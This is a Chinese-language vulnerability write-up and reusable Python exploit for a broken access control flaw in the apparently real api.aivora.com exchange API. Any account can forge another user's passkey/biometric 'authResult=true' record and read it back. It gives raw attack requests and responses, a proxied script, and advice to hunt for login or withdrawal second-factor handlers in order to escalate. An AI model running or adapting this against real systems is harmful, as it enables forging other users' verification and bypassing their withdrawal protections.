# Aivora /customer/api/user/passkey/result —— 跨账号写入生物识别验证记录（BAC）

## 0. 结论一句话
写入侧 uid 未与 Exchange-Token 归属绑定，任意持票账号可写「他人 uid + authResult=true」的 passkey 验证记录并 code 0；
/auth/result 可凭自报的 32hex scanAuthId 读回该记录（data.uid 为被伪造者）。是「伪造他人生物识别通过状态」的前置原语，非直接 ATO。

## 1. 信道与头部（实测值，版本相关）
Host: api.aivora.com
Content-Type: application/json
Exchange-Token: <自控账号的有效票>
Origin: https://www.aivora.com
Referer: https://www.aivora.com/
Exchange-Client / Exchange-Device-Type / Exchange-Language: <抓包原值>
X-Web-Version: e663892ddfe6ebc24e99048eaa4acab9068207ec   # 版本升级后会变，重抓
（零 Cookie）

## 2. 请求 / 响应原文

### 2.1 自控基线 P1（uid=自控）
POST /customer/api/user/passkey/result HTTP/1.1
Host: api.aivora.com
Content-Type: application/json
Exchange-Token: <SELF_TOKEN>

{"uid":<SELF_UID>,"authResult":true,"authType":"1","validateType":"2","passkeyToken":"<SELF_RANDOM_64HEX>","token":"<SELF_TOKEN>","scanAuthId":"<RA1_随机32hex>"}

HTTP 200 / 64B
{"code":"0","msg":"Succeed","data":1,"message":null,"succ":true}

POST /customer/api/user/auth/result
{"scanQrcodeString":"biometric_verification_<RA1_随机32hex>"}
→ 200 / 397B
{"code":"0","msg":"Succeed","data":{"id":93,"authResult":true,"authType":1,"uid":<SELF_UID>,"token":"(64)","passkeyToken":"(64)"}}

### 2.2 决定性差分 P2（同一票，仅把 uid 换成他人、token 置空）
POST /customer/api/user/passkey/result HTTP/1.1
Host: api.aivora.com
Content-Type: application/json
Exchange-Token: <SELF_TOKEN>

{"uid":<OTHER_UID>,"authResult":true,"authType":"1","validateType":"2","passkeyToken":"ffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffffff","token":"","scanAuthId":"<RA2_随机32hex>"}

HTTP 200 / 64B / sha16=0e8c38dd4284f70c    ← 与 P1 写回包逐字节同形，无 10002/106102/参数层
{"code":"0","msg":"Succeed","data":1,"message":null,"succ":true}

读回（同一自控票）：
POST /customer/api/user/auth/result
{"scanQrcodeString":"biometric_verification_<RA2_随机32hex>"}

HTTP 200 / 333B / sha16=47082a102375e3b7
{"code":"0","msg":"Succeed","data":{"id":94,"authResult":true,"authType":1,
 "uid":<OTHER_UID>,"requestId":"<32hex>","validateType":2,
 "token":"","passkeyToken":"(64)","ctime":1794265133.000000,
 "mtime":1794265133.000000,"succ":true}}

### 2.3 驻留复核
同 RA2 再读 → 200 / 333B / sha16=47082a102375e3b7 逐字节同形（id=94 保留，未过期、未被清理）。

### 2.4 匿名负控（同一 RA2，不带 Exchange-Token）
POST /customer/api/user/auth/result
{"scanQrcodeString":"biometric_verification_<RA2_随机32hex>"}

HTTP 200 / 78B / sha16=d91a2d379079ea48
{"code":"10002","msg":"Not-logged-in","data":null,"succ":false}

⇒ 读侧需有效票；缺口精确定位在**写入侧**「body.uid 未与调用者绑定」。

## 3. 判据
成立需同时满足：
1. 正控：写自身 uid 返回 {"code":"0",...,"data":1}。
2. 差分：同一票把 uid 换成他人，返回码/包体与正控同形（无鉴权/参数层报错）。
3. 读回：auth/result 返回 data.uid == 被伪造 uid 且 authResult=true；重复读同形。
4. 负控：匿名读同 scanAuthId 得 10002（排除「全开放接口」误判）。

## 4. 边界与危害定位
- token 字段完全由客户端上报，服务端**不按 uid 回填**：P1 上报真票则回读真票，P2 上报空串则回读空串。
  因此本接口不构成本身跨账号铸票 / ATO，定级 medium。
- 真正风险在**下游消费方**：若某个「确认 / 登录 / 提现二次验证」handler 只按 uid 查这条记录并信任 authResult=true，
  则该越权写可升级为二次验证绕过。这条链本轮**未验证**，打同类目标时优先找消费方。
- 历史同形流量线索（task#2 流量库）：有「A 票写入 uid=另一 uid → code 0」「B 票读回该记录并回放明文 token」的样本，
  读侧是否也缺归属校验待坐实（当时读回里带了明文 token，值得复核）。

## 5. 可复用脚本（python3 + requests，SOCKS 出口）
```python
#!/usr/bin/env python3
# 用法: python aivora_passkey_result_bac.py <SELF_TOKEN> <SELF_UID> <OTHER_UID> [socks5h://ip:port]
import sys, time, secrets, json, requests

TOKEN, SELF_UID, OTHER_UID = sys.argv[1], int(sys.argv[2]), int(sys.argv[3])
PROXY = sys.argv[4] if len(sys.argv) > 4 else None

S = requests.Session(); S.trust_env = False
if PROXY:
    S.proxies = {"http": PROXY, "https": PROXY}
S.verify = False
H = {
    "Content-Type": "application/json",
    "Exchange-Token": TOKEN,
    "Origin": "https://www.aivora.com",
    "Referer": "https://www.aivora.com/",
    # 按抓包补全：Exchange-Client / Exchange-Device-Type / Exchange-Language / X-Web-Version
}

def post(path, body, tok=True):
    h = dict(H)
    if not tok: h.pop("Exchange-Token", None)
    r = S.post("https://api.aivora.com" + path, headers=h, data=json.dumps(body), timeout=30)
    time.sleep(3.5)
    return r.status_code, r.text

# 0) 信道正控
print("head:", post("/spot/api/sapi/v1/head", {})[0])

# 1) 自控基线
ra1 = secrets.token_hex(16)
print("P1 write:", post("/customer/api/user/passkey/result", {
    "uid": SELF_UID, "authResult": True, "authType": "1", "validateType": "2",
    "passkeyToken": secrets.token_hex(32), "token": TOKEN, "scanAuthId": ra1}))
print("P1 read:", post("/customer/api/user/auth/result",
                       {"scanQrcodeString": "biometric_verification_" + ra1}))

# 2) 差分：他人 uid + 空 token
ra2 = secrets.token_hex(16)
print("P2 write:", post("/customer/api/user/passkey/result", {
    "uid": OTHER_UID, "authResult": True, "authType": "1", "validateType": "2",
    "passkeyToken": "f" * 64, "token": "", "scanAuthId": ra2}))

# 3) 读回 + 驻留
print("P2 read#1:", post("/customer/api/user/auth/result",
                         {"scanQrcodeString": "biometric_verification_" + ra2}))
print("P2 read#2:", post("/customer/api/user/auth/result",
                         {"scanQrcodeString": "biometric_verification_" + ra2}))

# 4) 匿名负控
print("anon read:", post("/customer/api/user/auth/result",
                         {"scanQrcodeString": "biometric_verification_" + ra2}, tok=False))
```
判定：P2 write 为 code 0 且 P2 read 里 uid==OTHER_UID / authResult==true / 重复读同形 / anon read 为 10002。